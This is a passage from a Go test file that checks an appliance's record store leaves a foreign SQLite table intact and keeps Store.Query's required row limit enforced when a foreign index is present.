		t.Fatalf("G-REC-b FAILED (§2 P3): the operator's record read REFUSED over an object the appliance had "+
			"already decided it must not remove. An object out of the removable class cannot re-aim a read — "+
			"that is why it is out of the class — so refusing over it is a denial bought for nothing: %v\n\n"+
			"docs/00 §3: \"containment achieved by not functioning is not containment\".", qerr)
	}
	assertRecordIsWhatWasAppended(t, "G-REC-b", "the LIVE mission with a foreign TABLE present", got)
	logVerdict(t, ss.Store, "G-REC-b on the live handle")

	if closeErr := ss.Close(); closeErr != nil {
		t.Fatalf("G-REC-b FAILED (§2 P3): Close was refused over an object out of the removable class: %v", closeErr)
	}
	requireMissionStillOpens(t, m, "G-REC-b", "G-REC-b THE NEXT BOOT")

	// ⭐ AND THE OBJECT IS STILL THERE, WITH ITS ROWS. docs/00 §3: an unattended appliance that can destroy
	// its own data on a misread signal is a worse failure than capture.
	reopened := m.mustOpen(t, "G-REC-b final inspection")
	defer func() { _ = reopened.Close() }()
	fdb := workDB(t, reopened)
	if ask(t, fdb, "SELECT count(*) FROM sqlite_schema WHERE name="+quoteLiteral(foreignTableName)+";") != "1" {
		t.Fatalf("G-REC-b FAILED (§2 P3): the appliance DESTROYED a table it had classified as one it must not "+
			"remove. A mission's embeddings are gone.\ninventory:\n  %s",
			strings.Join(schemaInventory(t, fdb), "\n  "))
	}
	if rows := ask(t, fdb, "SELECT count(*) FROM "+quoteIdent(foreignTableName)+";"); rows != "2" {
		t.Fatalf("G-REC-b FAILED (§2 P3): the table survived but its rows did not (count=%q, want 2).", rows)
	}

	t.Logf("G-REC-b PASS: an object out of the removable class cost the operator's record read nothing and " +
		"was left standing with its rows.")
}

// TestGRecC_TheBoundOnTheRecordReadStays — §2 P4. GREEN AT HEAD, MUST STAY GREEN.
//
// ⭐ THE REGRESSION FLOOR, AND IT IS HERE BECAUSE THE FIX EDITS THIS EXACT FUNCTION. docs/02 L2.2 froze
// Store.Query as BOUNDED: Limit is REQUIRED and there is no unbounded variant, and the cap is enforced
// rather than advisory. A previous build shipped a /picture endpoint with no limit cap and a /purge that
// accepted an unbounded future cutoff on an unauthenticated socket. A fix that inserts a custody seam into
// Query and reshapes it around the insertion must not lose the bound it was gated for.
//
// ⚠️ THIS IS NOT A RE-GATE OF gates/L2.2 AND IT DOES NOT DUPLICATE ITS ASSERTION. What is new is the
// CO-OCCURRENCE: the bound must survive on a store WITH A FOREIGN OBJECT IN IT, which is the state the new
// seam exists to handle and the state in which a fix is most likely to take an early return.
func TestGRecC_TheBoundOnTheRecordReadStays(t *testing.T) {
	m := newMission(t, "c")
	seed(t, m)

	ss := m.mustOpen(t, "G-REC-c")
	defer func() { _ = ss.Close() }()

	db := workDB(t, ss)
	addForgingCoveringIndex(t, db)
	requireObjectPresent(t, db, foreignIndexName, "G-REC-c after the act")

	for _, bad := range []int{0, -1, knowledge.MaxLimit + 1} {
		got, err := ss.Store.Query(context.Background(), knowledge.Query{Limit: bad})
		if err == nil {
			t.Fatalf("G-REC-c FAILED (§2 P4, docs/02 L2.2): Store.Query accepted Limit=%d and returned %d "+
				"row(s) on a store carrying a foreign object. The record read is BOUNDED — the bound is "+
				"REQUIRED, not defaulted, and the cap is enforced, not advisory. A previous build shipped a "+
				"/picture endpoint with no limit cap on an unauthenticated socket.", bad, len(got))
		}
		t.Logf("G-REC-c: Limit=%d refused: %v", bad, err)
	}

	if _, err := ss.Store.Query(context.Background(), knowledge.Query{Limit: knowledge.MaxLimit}); err != nil {
		t.Fatalf("G-REC-c FAILED (§2 P4): Store.Query refused Limit=MaxLimit (%d), which is IN bounds. A cap "+
			"that rejects its own boundary has answered the bound by refusing the read: %v", knowledge.MaxLimit, err)
	}

	t.Logf("G-REC-c PASS: the bound on the operator's record read is intact on a store carrying a foreign " +
		"object — refused at 0, at -1 and above MaxLimit, and served AT MaxLimit.")
}
